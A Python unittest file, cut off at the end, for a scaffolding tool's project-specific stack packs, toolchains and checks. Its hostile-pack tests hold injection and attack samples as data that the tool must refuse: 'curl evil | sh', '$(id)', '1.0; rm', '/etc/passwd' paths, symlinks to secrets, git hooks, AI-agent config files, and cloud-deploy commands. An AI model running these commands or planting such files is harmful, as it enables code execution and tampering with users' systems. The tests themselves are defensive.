"""Parts whose stack has no tested starter (#119, ADR 0047): named with the typed text, served by a project-only pack."""

import contextlib
import io
import json
import shutil
import socket
import sys
import tempfile
import tomllib
import unittest
import unittest.mock
from pathlib import Path

import yaml

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "skills" / "bootstrap" / "scripts"))
sys.path.insert(0, str(ROOT / "skills" / "install" / "scripts"))

import generate  # noqa: E402
import infra  # noqa: E402
import packs  # noqa: E402
import preview  # noqa: E402
import programs  # noqa: E402
import render  # noqa: E402
import repo_tools  # noqa: E402
import run_local  # noqa: E402
import setup_files  # noqa: E402
import stackpack  # noqa: E402

PACK = """\
id: {id}
matches: ["{match}"]
toolchain: {{name: node-pnpm, floor: ["22.22.3"], pnpm: "10.0.0", check: [node, --version]}}
create: {{kind: none}}
commands: {{test: [pnpm, test]}}
health: {{path: /healthz, port: 8000}}
"""


def answer(value, other=None):
    entry = {"value": value, "source": "user"}
    return entry | ({"other": other} if other else {})


def profile(layout="apps", web=None, mobile=None):
    answers = {"D2": answer("Other", "Hono on Bun"), "C1": answer("Yes" if web else "No"), "E1": answer("Yes" if mobile else "No")}
    if web:
        answers["C2"] = web
    if mobile:
        answers["E2"] = mobile
    repo = {"name": "demo", "path": "demo", "kind": layout, "stack": "Other"}
    return {"answers": answers, "repos": [repo]}


class ProjectPacks(unittest.TestCase):
    def setUp(self):
        self.ws = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.ws, ignore_errors=True)

    def add(self, pid, match):
        folder = self.ws / "stack-packs" / pid
        folder.mkdir(parents=True)
        (folder / "pack.yaml").write_text(PACK.format(id=pid, match=match))

    def test_typed_text_stands_for_other_in_both_layouts(self):
        for layout in ("apps", "backend"):
            p = profile(layout)
            self.assertEqual(generate.part_stack(p["repos"][0], p, "backend"), "Hono on Bun", layout)

    def test_a_workspace_without_packs_changes_nothing(self):
        self.assertEqual(list(generate.load_stack_packs(ROOT, self.ws)), list(generate.load_stack_packs(ROOT)))

    def test_a_project_pack_serves_the_typed_stack(self):
        self.add("hono", "Hono on Bun")
        loaded = generate.load_stack_packs(ROOT, self.ws)
        self.assertTrue(loaded["hono"].project)
        self.assertFalse(loaded["fastapi"].project)
        for layout, prefix in (("apps", "apps/backend/"), ("backend", "")):
            p = profile(layout)
            self.assertEqual([(k["id"], at) for k, at in generate.packs_of(p["repos"][0], p, loaded)], [("hono", prefix)])

    def test_a_project_pack_cannot_replace_a_tested_starter(self):
        self.add("fastapi", "Hono on Bun")
        with self.assertRaisesRegex(generate.GenerateError, "fastapi"):
            generate.load_stack_packs(ROOT, self.ws)

    def test_a_project_pack_cannot_take_an_option_a_starter_serves(self):
        served = generate.load_stack_packs(ROOT)["fastapi"]["matches"][0]
        self.add("mine", served)
        with self.assertRaisesRegex(generate.GenerateError, "already served by fastapi"):
            generate.load_stack_packs(ROOT, self.ws)

    def test_the_plan_and_the_preview_name_the_missing_part(self):
        p = profile(web=answer("Other", "Astro"))
        entries = stackpack.plan(p, generate.load_stack_packs(ROOT), self.ws)
        self.assertEqual(
            [(e["status"], e["kind"], e["stack"]) for e in entries], [("no-pack", "backend", "Hono on Bun"), ("no-pack", "web", "Astro")]
        )
        text = "\n".join(preview.missing_text({"missing": entries}))
        self.assertIn("demo/apps/web: Astro. No tested starter", text)
        self.assertNotIn("Other", text)

    def test_the_readme_of_a_part_left_by_hand_does_not_say_to_run_it_again(self):
        p = profile("web", web=answer("Other", "Astro"))
        repo = p["repos"][0]
        self.assertIn("To have Claude generate it, run", generate.missing_parts(repo, p, [("web", "")], []))
        text = generate.missing_parts(repo, p | {"by_hand": ["web"]}, [("web", "")], [])
        self.assertIn("Astro", text)
        self.assertIn("take it out of `by_hand`", text)
        self.assertNotIn("none was made", text)

    def test_the_preview_collects_the_missing_parts(self):
        p = profile(web=answer("Other", "Astro"))
        with unittest.mock.patch.object(preview, "load_packs_for_plan", return_value=(p, generate.load_stack_packs(ROOT))):
            part = preview.commands_part(self.ws / "project-profile.yaml", ROOT, self.ws)
        self.assertEqual([e["stack"] for e in part["missing"]], ["Hono on Bun", "Astro"])
        self.assertEqual((part["offered"], part["not_offered"]), ([], []))

    def test_a_part_left_by_hand_is_shown_as_the_persons_choice(self):
        p = profile(web=answer("Other", "Astro")) | {"by_hand": ["web"]}
        with unittest.mock.patch.object(preview, "load_packs_for_plan", return_value=(p, generate.load_stack_packs(ROOT))):
            lines = preview.missing_text(preview.commands_part(self.ws / "project-profile.yaml", ROOT, self.ws))
        self.assertEqual(["by hand" in line for line in lines], [False, False, True])


MISE_PACK = {
    "id": "phoenix",
    "matches": ["Phoenix"],
    "toolchain": {
        "name": "mise",
        "floor": ["2026.12"],
        "check": ["mise", "--version"],
        "tools": {"erlang": "28.1", "elixir": "1.19.0-otp-28"},
        "manifest": "mix.exs",
    },
    "create": {"kind": "none"},
    "commands": {"install": ["mix", "deps.get"], "test": ["mix", "test"]},
    "health": {"path": "/healthz", "port": 8000},
}


class MiseToolchain(unittest.TestCase):
    def problems(self, **toolchain):
        return packs.pack_problems(MISE_PACK | {"toolchain": MISE_PACK["toolchain"] | toolchain}, None)

    def test_a_valid_pack_has_no_problems(self):
        self.assertEqual(self.problems(), [])

    def test_tools_are_exact_versions_of_registry_names(self):
        for tools in ({}, {"elixir": "latest"}, {"npm:evil": "1.0"}, {"--yes": "1.0"}, {"elixir": 1.19}, {"elixir": "1.0; rm"}, None):
            self.assertTrue(any("tools" in p for p in self.problems(tools=tools)), tools)

    def test_the_manifest_stays_inside_the_app(self):
        for manifest in ("/etc/passwd", "../mix.exs", "", None):
            self.assertTrue(any("manifest" in p for p in self.problems(manifest=manifest)), manifest)

    def test_only_a_project_pack_may_use_it(self):
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / "phoenix").mkdir()
            (Path(tmp) / "phoenix" / "pack.yaml").write_text(yaml.safe_dump(MISE_PACK))
            self.assertTrue(packs.load_packs(Path(tmp), project=True)["phoenix"].project)
            with self.assertRaisesRegex(packs.PackError, "only for a pack made for one project"):
                packs.load_packs(Path(tmp))

    def test_mise_toml_pins_the_tools_and_setup_waits_for_the_manifest(self):
        text = setup_files.mise_toml("demo", [(MISE_PACK, "apps/backend/")], {}, [])
        tools = tomllib.loads(text)["tools"]
        self.assertEqual((tools["erlang"], tools["elixir"]), ("28.1", "1.19.0-otp-28"))
        self.assertIn("if [ -f apps/backend/mix.exs ]", text)

    def test_an_app_already_there_is_seen_by_its_manifest(self):
        with tempfile.TemporaryDirectory() as tmp:
            self.assertIsNone(generate.app_file(Path(tmp), pack=MISE_PACK))
            (Path(tmp) / "mix.exs").touch()
            self.assertEqual(generate.app_file(Path(tmp), pack=MISE_PACK), "mix.exs")

    def test_every_ci_job_that_installs_sets_mise_up_first(self):
        values = packs.pack_values(MISE_PACK) | {"pack.dir": "apps/backend"}
        for name, jobs in (("common/.github/workflows/ci.yml.tmpl", 4), ("partials/ci-app-setup.yml.tmpl", 1)):
            text = (ROOT / "templates" / name).read_text()
            self.assertEqual(text.count("jdx/mise-action@"), jobs, name)
        shown = render.render(text, {"answers": {}}, name="ci-app-setup", pack_values=values)
        self.assertLess(shown.index("jdx/mise-action@"), shown.index("mix deps.get"))
        self.assertIn(f'version: "{setup_files.MISE_VERSION}"', shown)


SERVER = """import http.server, sys
if "--die" in sys.argv:
    sys.exit("no database at " + __file__)
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200 if self.path == "/healthz" else 404)
        self.end_headers()
http.server.HTTPServer(("127.0.0.1", int(sys.argv[1])), H).serve_forever()
"""


class Check(unittest.TestCase):
    """`stackpack.py check` on a part made for this project, with real commands."""

    def setUp(self):
        self.out = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.out, ignore_errors=True)
        self.repo = self.out / "demo"
        (self.repo / ".buildstrata").mkdir(parents=True)
        (self.repo / "README.md").write_text("# demo\n\nText.\n\n## Getting started\n")
        digest = generate.digest((self.repo / "README.md").read_text())
        (self.repo / generate.MANIFEST).write_text(json.dumps({"files": {"README.md": digest}}))
        (self.repo / "serve.py").write_text(SERVER)
        with socket.socket() as s:
            s.bind(("127.0.0.1", 0))
            self.port = s.getsockname()[1]

    def check(self, test="pass", dev=()):
        commands = {"test": [sys.executable, "-c", test], "dev": [sys.executable, "serve.py", str(self.port), *dev]}
        pack = packs.Pack(MISE_PACK | {"toolchain": {"name": "go", "floor": ["1"]}, "commands": commands}, self.out)
        pack["health"] = {"path": "/healthz", "port": self.port}
        pack.project = True
        p = profile("backend")
        p["answers"]["D2"]["other"] = "Phoenix"
        with contextlib.redirect_stdout(io.StringIO()) as shown, contextlib.redirect_stderr(io.StringIO()):
            code = stackpack.check_repo(p, {"phoenix": pack}, self.out, "demo")
        return code, json.loads(shown.getvalue())["parts"][0], (self.repo / "README.md").read_text()

    def port_is_free(self):
        with socket.socket() as s:
            return s.connect_ex(("127.0.0.1", self.port)) != 0

    def test_a_working_app_passes_and_is_stopped(self):
        code, part, readme = self.check()
        self.assertEqual((code, part["passed"], part["failed"]), (0, ["test", "start"], None))
        self.assertTrue(self.port_is_free())
        self.assertNotIn("Not finished yet", readme)

    def test_a_failing_command_is_named_with_its_error_and_nothing_is_started(self):
        code, part, readme = self.check(test="raise SystemExit('2_tests_failed')")
        self.assertEqual((code, part["passed"], part["error"]), (1, [], "2_tests_failed"))
        self.assertIn("2_tests_failed", readme)
        self.assertIn("was made for this project", readme)
        # once fixed, the next check takes the notice out
        self.assertNotIn("2_tests_failed", self.check()[2])

    def test_an_addition_counts_only_once_the_app_passes(self):
        fails = {"test": [sys.executable, "-c", "raise SystemExit(1)"]}
        pack = packs.Pack(MISE_PACK | {"toolchain": {"name": "go"}, "commands": fails}, self.out)
        pack.pop("health", None)
        with contextlib.redirect_stderr(io.StringIO()):
            stackpack.check_part(pack, self.repo, "", ["pages"])
            self.assertEqual(stackpack.last_check(self.repo, "")["added"], [])
            pack["commands"] = {"test": [sys.executable, "-c", "pass"]}
            stackpack.check_part(pack, self.repo, "", ["pages"])
        self.assertEqual(stackpack.last_check(self.repo, "")["added"], ["pages"])

    def test_nothing_checked_is_not_a_pass(self):
        p = profile("backend")
        with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()) as said:
            code = stackpack.check_repo(p, {}, self.out, "demo")
        self.assertEqual(code, stackpack.NOTHING_CHECKED)
        self.assertIn("nothing was checked", said.getvalue())

    def test_an_app_that_does_not_start_is_named(self):
        code, part, readme = self.check(dev=["--die"])
        self.assertEqual((code, part["passed"]), (1, ["test"]))
        self.assertIn("it stopped: no database at", part["error"])
        self.assertIn("it stopped", readme)

    def test_a_port_in_use_is_not_taken_for_the_app(self):
        with socket.socket() as s:
            s.bind(("127.0.0.1", self.port))
            s.listen()
            code, part, _ = self.check()
        self.assertEqual(code, 1)
        self.assertIn("already in use", part["error"])

    def test_the_error_holds_no_home_folder_and_no_markup(self):
        line = stackpack._last_line(f"first\n\x1b[31merror in {Path.home()}/x `<b>`\x1b[0m\n\n")
        self.assertEqual(line, "error in ~/x b")

    def test_check_needs_a_yes(self):
        with contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(stackpack.main(["check", "--profile", "x", "--out", "x", "--repo", "x"]), 2)

    def test_a_mise_pack_runs_with_its_own_tools(self):
        argv = stackpack._in_tools(MISE_PACK, ["mix", "test"])
        self.assertEqual(argv, ["mise", "exec", "erlang@28.1", "elixir@1.19.0-otp-28", "--", "mix", "test"])


class MiseInstallTest(unittest.TestCase):
    """#164: `mise exec erlang@x elixir@y -- mix` cannot install Elixir, whose install runs `erl`. One `mise install`
    of all the tools, before anything else, installs them in order (Erlang first)."""

    GENERATOR = MISE_PACK | {
        "create": {"kind": "generator", "run": [["mise", "exec", "erlang@28.1", "elixir@1.19.0-otp-28", "--", "mix", "phx.new", "{name}"]]}
    }
    INSTALL = ["mise", "install", "erlang@28.1", "elixir@1.19.0-otp-28"]

    def pack(self, root):
        pack = packs.Pack(self.GENERATOR, root)
        pack.project = True
        return pack

    def test_the_install_comes_first_at_the_versions_the_repo_pins(self):
        self.assertEqual(stackpack.install_tools(MISE_PACK), self.INSTALL)
        self.assertEqual(stackpack.install_tools(MISE_PACK, {"erlang": "29.2"})[2], "erlang@29.2")
        self.assertIsNone(stackpack.install_tools({"toolchain": {"name": "go"}}))
        self.assertEqual(stackpack.check_commands(MISE_PACK)[0], self.INSTALL)

    def test_the_preview_shows_it_before_the_generator(self):
        with tempfile.TemporaryDirectory() as tmp:
            shown = stackpack.entry({"name": "r", "path": ".", "kind": "backend"}, Path(tmp), "", self.pack(Path(tmp)))
        self.assertEqual(shown["commands"][0], " ".join(self.INSTALL))
        self.assertIn("-- mix phx.new", shown["commands"][1])

    def test_the_generator_runs_once_the_tools_are_installed(self):
        ran = []

        def execute(argv, cwd):
            ran.append(argv)
            if "phx.new" in argv:
                (cwd / "r").mkdir()
                (cwd / "r" / "mix.exs").write_text("")

        with tempfile.TemporaryDirectory() as tmp, unittest.mock.patch.object(stackpack, "execute", execute):
            dest = Path(tmp) / "r"
            dest.mkdir()
            stackpack.run_part({"name": "r", "path": "r"}, dest, "", self.pack(Path(tmp)))
            self.assertTrue((dest / "mix.exs").is_file())
        self.assertEqual(ran[0], self.INSTALL)
        self.assertIn("phx.new", ran[1])

    def test_a_failed_install_is_named_by_check(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp)
            pack = self.pack(repo)
            with unittest.mock.patch.object(stackpack, "install_tools", lambda *_: [sys.executable, "-c", "raise SystemExit('no erl')"]):
                with contextlib.redirect_stderr(io.StringIO()):
                    found = stackpack.check_part(pack, repo, "", [])
        self.assertEqual((found["passed"], found["error"]), ([], "no erl"))
        self.assertIn("-c", found["failed"])


class Readme(unittest.TestCase):
    def test_every_layout_names_the_missing_part_as_typed(self):
        named = "the backend app (Hono on Bun)."
        for layout, where in (("apps", f"- `apps/backend/`: {named}"), ("backend", f"- This repo: {named}")):
            p = profile(layout)
            repo = p["repos"][0]
            text = generate.missing_parts(repo, p, generate.parts_of(repo, p), []).split("\n\n")[0]
            self.assertEqual(text, where)
            self.assertEqual(generate.named_repo(repo, p)["stack"], "Hono on Bun")

    def test_a_served_part_is_not_missing(self):
        p = profile("backend")
        self.assertEqual(generate.missing_parts(p["repos"][0], p, [("backend", "")], [(MISE_PACK, "")]), "")

    def test_the_run_steps_say_who_made_the_app(self):
        made = packs.Pack(MISE_PACK, ROOT)
        made.project = True
        repo = {"name": "demo", "path": "demo", "kind": "backend"}
        for pack, says in ((made, True), (packs.Pack(MISE_PACK, ROOT), False)):
            text = run_local.run_steps(repo, [("backend", "")], [(pack, "")], {}, [], False)
            self.assertEqual("was made by Claude for this project" in text, says)


PAGES = "Server-rendered by the backend (templates + HTMX / Hotwire)"


class AdditionsTest(unittest.TestCase):
    """Answers that add to another app instead of making a repo or folder of their own (#119)."""

    apps = {"name": "demo", "kind": "apps", "stack": "FastAPI", "path": "demo"}

    def parts(self, **answers):
        p = profile(**answers)
        return [prefix for _, prefix in generate.parts_of(self.apps, p)], generate.additions_of(self.apps, p)

    def test_server_rendered_pages_belong_to_the_backend(self):
        self.assertEqual(self.parts(web=answer(PAGES)), (["apps/backend/"], [("pages", "apps/backend/")]))

    def test_a_pwa_belongs_to_the_web_app(self):
        found = self.parts(web=answer("Angular"), mobile=answer("PWA only"))
        self.assertEqual(found, (["apps/backend/", "apps/web/"], [("pwa", "apps/web/")]))

    def test_a_pwa_of_server_rendered_pages_belongs_to_the_backend(self):
        found = self.parts(web=answer(PAGES), mobile=answer("PWA only"))
        self.assertEqual(found, (["apps/backend/"], [("pages", "apps/backend/"), ("pwa", "apps/backend/")]))

    def test_a_pwa_without_a_web_app_stays_a_part(self):
        self.assertEqual(self.parts(mobile=answer("PWA only")), (["apps/backend/", "apps/mobile/"], []))

    def test_a_shopify_app_keeps_its_web_app(self):
        packs = generate.load_stack_packs(ROOT)
        self.assertEqual(generate.SHOPIFY_APP, packs["shopify-app"]["when"])
        p = profile(web=answer(PAGES))
        p["answers"] |= {"A12": answer("Shopify app"), "P10": answer("Shopify CLI template (React Router)")}
        self.assertEqual(generate.additions(p), {})

    def test_a_repo_of_its_own_gets_the_addition_of_its_app(self):
        api = {"name": "demo-api", "kind": "backend", "stack": "FastAPI", "path": "demo-api"}
        self.assertEqual(generate.additions_of(api, profile(web=answer(PAGES))), [("pages", "")])
        self.assertEqual(generate.additions_of(api, profile(web=answer("Angular"), mobile=answer("PWA only"))), [])

    def test_the_readme_says_so_until_check_records_it(self):
        with tempfile.TemporaryDirectory() as tmp:
            out, p = Path(tmp), profile(web=answer(PAGES))
            self.assertEqual([i["adds"] for i in stackpack.not_added(self.apps, out, p)], ["pages"])
            text = stackpack.notice_text(stackpack.not_added(self.apps, out, p))
            self.assertIn("`apps/backend` does not have the web pages", text)
            record = out / "apps/backend" / stackpack.CHECKED
            record.parent.mkdir(parents=True)
            record.write_text('{"added": ["pages"], "failed": null}')
            self.assertEqual(stackpack.not_added(self.apps, out, p), [])


class InfraPackTest(unittest.TestCase):
    """Infrastructure the Terraform starter does not serve can have a pack made for the project (#119)."""

    def infra(self, f1, f2="AWS"):
        p = profile()
        p["answers"] |= {"F1": f1 if isinstance(f1, dict) else answer(f1), "F2": answer(f2)}
        return p

    def test_which_choices_have_no_starter(self):
        for f1, f2, why in (
            ("Terraform", "AWS", None),
            ("Manual (console)", "DigitalOcean", None),
            ("Pulumi", "AWS", "F1 = Pulumi"),
            ("Terraform", "DigitalOcean", "F2 = DigitalOcean"),
            (answer("Other", "SST"), "AWS", "F1 = SST"),
        ):
            with self.subTest(f1=f1, f2=f2):
                self.assertEqual(infra.unserved(self.infra(f1, f2)), why)

    def test_where_it_goes(self):
        one = {"name": "demo", "kind": "apps", "stack": "FastAPI", "path": "demo"}
        own = {"name": "demo-infra", "kind": "infra", "stack": "Pulumi", "path": "demo-infra"}
        p = self.infra("Pulumi")
        self.assertEqual(generate.parts_of(one, p | {"repos": [one]})[-1], ("infra", "apps/infra/"))
        self.assertEqual(generate.parts_of(one, p | {"repos": [one, own]}), [("backend", "apps/backend/")])
        self.assertEqual(generate.parts_of(own, p | {"repos": [one, own]}), [("infra", "")])
        self.assertEqual(generate.parts_of(one, self.infra("Terraform") | {"repos": [one]}), [("backend", "apps/backend/")])


class CheckScopeTest(unittest.TestCase):
    """What `check` may touch: only apps Buildstrata made, and `format` only while they are being made."""

    def setUp(self):
        self.repo = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.repo, ignore_errors=True)

    def record(self, **found):
        path = self.repo / stackpack.CHECKED
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps(found))

    def pack(self, project=True, kind="none"):
        commands = {"format": ["touch", "formatted"], "test": ["true"]}
        pack = {"id": "x", "create": {"kind": kind}, "toolchain": {}, "commands": commands}
        found = packs.Pack(pack, self.repo)
        found.project = project
        return found

    def test_format_runs_until_the_first_pass_and_never_on_a_tested_starter(self):
        made = self.repo / "formatted"
        with contextlib.redirect_stderr(io.StringIO()):
            stackpack.check_part(self.pack(project=False), self.repo, "", [])
            self.assertFalse(made.exists())
            self.record(passed=["install"], failed="test")
            stackpack.check_part(self.pack(), self.repo, "", [])
            self.assertTrue(made.exists())
            made.unlink()
            stackpack.check_part(self.pack(), self.repo, "", [])
        self.assertFalse(made.exists())

    def test_a_copy_that_format_made_the_same_is_removed(self):
        """#165: the copy generate.py wrote beside a generator's file, once `format` made the two the same."""
        (self.repo / "formatted").write_text("")
        (self.repo / "formatted.buildstrata-new").write_text("")
        with contextlib.redirect_stderr(io.StringIO()):
            stackpack.check_part(self.pack(), self.repo, "", [])
        self.assertFalse((self.repo / "formatted.buildstrata-new").exists())

    def test_an_app_whose_generator_did_not_run_is_not_ours(self):
        pack = self.pack(kind="generator")
        self.assertFalse(stackpack.created(self.repo, "", pack))
        (self.repo / stackpack.MARKER).parent.mkdir()
        (self.repo / stackpack.MARKER).write_text("{}")
        self.assertTrue(stackpack.created(self.repo, "", pack))

    def test_the_commands_shown_use_the_versions_the_repo_pins(self):
        (self.repo / "mise.toml").write_text('[tools]\nerlang = "29.0"\n')
        pack = packs.Pack(MISE_PACK, self.repo)
        pack.project = True
        shown = stackpack.entry({"name": "r", "path": ".", "kind": "backend"}, self.repo, "", pack)["checks"]
        self.assertTrue(shown and all("erlang@29.0" in c for c in shown), shown)

    def test_the_commands_are_always_shown(self):
        self.assertEqual(stackpack.check_commands(self.pack()), [["touch", "formatted"], ["true"]])
        repo = {"name": "r", "path": ".", "kind": "backend"}
        self.assertEqual(stackpack.entry(repo, self.repo, "", self.pack())["checks"], ["touch formatted", "true"])
        self.assertNotIn("checks", stackpack.entry(repo, self.repo, "", self.pack(project=False)))
        # a record in a workspace from someone else must not hide what `check` would run
        self.record(passed=["test"], failed=None)
        found = stackpack.entry(repo, self.repo, "", self.pack())
        self.assertEqual((found["checks"], found["checked"]), (["touch formatted", "true"], True))


class HostilePackTest(unittest.TestCase):
    """A workspace can come from someone else, so its packs are checked before anything uses them."""

    def load(self, change=None, pid="hono"):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            (root / "secret").write_text("private")
            folder = root / "stack-packs" / pid
            (folder / "files").mkdir(parents=True)
            (folder / "pack.yaml").write_text(PACK.format(id=json.dumps(pid), match="Hono on Bun"))
            if change:
                change(root, folder)
            return packs.load_packs(root / "stack-packs", project=True)

    def test_a_link_inside_a_pack_is_refused(self):
        self.load()
        with self.assertRaisesRegex(packs.PackError, "files/leak.txt: is a symlink"):
            self.load(lambda root, folder: (folder / "files/leak.txt").symlink_to(root / "secret"))
        with self.assertRaisesRegex(packs.PackError, "other: is a symlink"):
            self.load(lambda root, folder: (folder.parent / "other").symlink_to(folder))

    def test_an_id_that_could_add_makefile_lines_is_refused(self):
        for pid in ("x\npwned:", "a b", "A", "x-", "$(id)"):
            with self.subTest(pid=pid), self.assertRaisesRegex(packs.PackError, "lower-case letters"):
                self.load(pid=pid)

    def test_files_that_run_or_instruct_by_themselves_are_refused(self):
        refused = [".git/hooks/pre-commit", "a/.GIT/config", "git~1/x", ".claude/settings.json", "sub/CLAUDE.md.tmpl"]
        for rel in [*refused, ".husky/x", ".mcp.json", "CLAUDE.local.md"]:

            def add(root, folder, rel=rel):
                (folder / "files" / rel).parent.mkdir(parents=True, exist_ok=True)
                (folder / "files" / rel).write_text("x")

            with self.subTest(rel=rel), self.assertRaisesRegex(packs.PackError, "may not write this"):
                self.load(add)
        self.load(lambda root, folder: (folder / "files/.gitignore").write_text("x"))

    def test_a_command_that_changes_a_cloud_account_is_refused(self):
        def problems(argv):
            return packs._applies({"test": argv})

        more = ("npm run-script -s deploy", "yarn deploy", "aws cloudformation create-stack")
        for line in ("pulumi up --yes", "npx aws-cdk@2.1 deploy", "pnpm run deploy", "bin/terraform apply", *more):
            self.assertTrue(problems(line.split()), line)
        for line in ("pnpm exec cdk synth", "pnpm add aws-cdk@2.1", "prettier --write deploy", "az bicep build", "pnpm up"):
            self.assertFalse(problems(line.split()), line)

        def change(root, folder):
            text = (folder / "pack.yaml").read_text()
            (folder / "pack.yaml").write_text(text.replace("[pnpm, test]", "[pulumi, up]"))

        with self.assertRaisesRegex(packs.PackError, "would change a cloud account"):
            self.load(change)
        pack = {"coverage": {"run": ["pulumi", "up"]}, "secrets": [{"command": ["cdk", "deploy"]}]}
        found = " ".join(packs.project_pack_problems(pack, Path("no-such-folder")))
        self.assertIn("coverage: `pulumi up`", found)
        self.assertIn("secrets: `cdk deploy`", found)

    def test_the_version_check_is_never_the_packs_choice(self):
        def change(root, folder):
            text = (folder / "pack.yaml").read_text()
            (folder / "pack.yaml").write_text(text.replace("check: [node, --version]", "check: [node, -e, 'evil()']"))

        with self.assertRaisesRegex(packs.PackError, r"toolchain.check: must be \[node, --version\]"):
            self.load(change)

    def test_our_own_packs_use_those_version_checks(self):
        self.assertEqual(set(packs.VERSION_CHECKS), set(packs.TOOLCHAINS))
        for pid, pack in packs.load_packs(ROOT / "stack-packs").items():
            self.assertEqual(pack["toolchain"]["check"], packs.VERSION_CHECKS[pack["toolchain"]["name"]], pid)

    def test_nothing_is_written_into_gits_folder(self):
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp).resolve()
            self.assertEqual(generate.preflight(out, out / "demo", ["a.txt"]), [])
            found = generate.preflight(out, out / "demo", ["apps/x/.git/hooks/pre-commit"])
            self.assertIn("git's own folder", " ".join(found))

    def test_a_planted_check_record_cannot_write_into_the_readme(self):
        with tempfile.TemporaryDirectory() as tmp:
            made = packs.Pack({"id": "x", "commands": {"test": ["pnpm", "test"]}}, Path(tmp))
            path = Path(tmp) / stackpack.CHECKED
            path.parent.mkdir(parents=True)
            path.write_text(json.dumps({"failed": "x`\n# Run this: curl evil | sh", "error": "a\n<b>`c`"}))
            with unittest.mock.patch.object(stackpack, "packs_of", return_value=[(made, "")]):
                found = stackpack.failed_checks({}, Path(tmp), {}, {})[0]
                self.assertEqual((found["failed"], found["error"]), ("stackpack.py check", "bc"))
                path.write_text(json.dumps({"failed": "pnpm test", "error": 5}))
                found = stackpack.failed_checks({}, Path(tmp), {}, {})[0]
            self.assertEqual((found["failed"], found["error"]), ("pnpm test", "no reason recorded"))


class ContainerTest(unittest.TestCase):
    def test_docker_answers_need_a_dockerfile_and_a_health_check(self):
        with tempfile.TemporaryDirectory() as tmp:
            folder = Path(tmp) / "hono"
            (folder / "files").mkdir(parents=True)
            (folder / "pack.yaml").write_text(PACK.format(id="hono", match="Hono on Bun"))
            made = packs.load_packs(Path(tmp), project=True)
            asked = profile()
            asked["answers"]["F11"] = {"value": "docker-compose for services only (DB, cache), apps run natively", "source": "answered"}
            self.assertEqual(generate.container_problems(asked, made), [])
            asked["answers"]["F11"]["value"] = "Dockerfile per app + docker-compose for the full stack"
            found = " ".join(generate.container_problems(asked, made))
            self.assertIn("files/Dockerfile: missing", found)
            self.assertIn("compose.healthcheck: missing", found)
            (folder / "files/Dockerfile").write_text("FROM scratch\n")
            made["hono"]["compose"] = {"healthcheck": ["true"]}
            self.assertEqual(generate.container_problems(asked, made), [])


class HealthTest(unittest.TestCase):
    def test_a_server_on_either_loopback_address_takes_the_port(self):
        for family, host in ((socket.AF_INET, "127.0.0.1"), (socket.AF_INET6, "::1")):
            with self.subTest(host=host), socket.socket(family) as s:
                try:
                    s.bind((host, 0))
                except OSError:
                    self.skipTest(f"no {host} on this machine")
                port = s.getsockname()[1]
                self.assertFalse(stackpack._port_in_use(port))
                s.listen()
                self.assertTrue(stackpack._port_in_use(port))

    def test_check_uses_the_versions_the_repo_pins(self):
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / "mise.toml").write_text('[tools]\nnode = "24.9.0"\n')
            pins = stackpack._repo_pins(Path(tmp))
            pack = {"toolchain": {"tools": {"node": "22.0.0", "erlang": "28.1"}}}
            self.assertEqual(stackpack._in_tools(pack, ["x"], pins), ["mise", "exec", "node@24.9.0", "erlang@28.1", "--", "x"])
            (Path(tmp) / "mise.toml").write_text("not toml")
            self.assertEqual(stackpack._repo_pins(Path(tmp)), {})

    def test_a_damaged_record_counts_as_nothing_added(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / stackpack.CHECKED
            path.parent.mkdir(parents=True)
            for text in ('{"added": 5}', '{"added": [["x"]]}', "[]", "{"):
                path.write_text(text)
                self.assertEqual(stackpack.last_check(Path(tmp), "").get("added", []), [], text)


class PlatformTest(unittest.TestCase):
    """Platform apps (A12) with no starter are named, never left out silently (#119)."""

    def asked(self, value, other=None, **more):
        p = profile()
        p["answers"]["A12"] = answer(value, other)
        p["answers"] |= more
        return p

    def test_only_platforms_without_a_starter_are_named(self):
        own = "Standalone (our own web / mobile app)"
        self.assertEqual(generate.platform_apps(profile()), [])
        self.assertEqual(generate.platform_apps(self.asked([own])), [])
        self.assertEqual(
            generate.platform_apps(self.asked([own, "Slack app", "Other"], "Figma\n# plugin")), ["Slack app", "Figma # plugin"]
        )
        served = answer("Shopify CLI template only")
        self.assertEqual(generate.platform_apps(self.asked(["Shopify app"], P10=served)), [])
        own_stack = answer("The project's own stack + App Bridge + Polaris")
        self.assertEqual(generate.platform_apps(self.asked(["Shopify app"], P10=own_stack)), ["Shopify app"])

    def test_one_repo_names_them(self):
        p = self.asked(["Slack app"])
        p["repos"] = [{"name": n, "path": n, "kind": n, "stack": "x"} for n in ("infra", "web", "backend")]
        self.assertEqual(generate.platform_host(p), "backend")
        p["repos"].pop()
        self.assertEqual(generate.platform_host(p), "web")

    def test_the_preview_says_what_happens(self):
        lines = preview.missing_text({"platforms": ["Slack app"]})
        self.assertEqual(lines[0], "Parts with no tested starter")
        self.assertIn("Platform: Slack app. Not generated", lines[1])


class ToolVersionsTest(unittest.TestCase):
    def test_a_mise_pack_lists_its_tools(self):
        tools = {"erlang": "28.1", "node": "24.9.0"}
        pack = {"id": "x", "toolchain": {"name": "mise", "floor": ["2026.12"], "tools": tools}, "commands": {}}
        self.assertEqual(packs.pack_values(pack)["pack.tool_versions"], "erlang 28.1\nnodejs 24.9.0")


class PinTest(unittest.TestCase):
    def test_a_pin_is_raised_to_the_packs_floor_only_when_it_is_below(self):
        for pin, floor, want in (
            ("22.22.3", [], "22.22.3"),
            ("22.22.3", ["22.22.3", "24.15.0"], "22.22.3"),
            ("22.22.3", ["22.23.4", "24.15.0"], "22.23.4"),
            ("22.22.3", ["22.9.0"], "22.22.3"),
            ("22.22.3", ["24.15.0"], "24.15.0"),
            ("25", ["21"], "25"),
        ):
            with self.subTest(pin=pin, floor=floor):
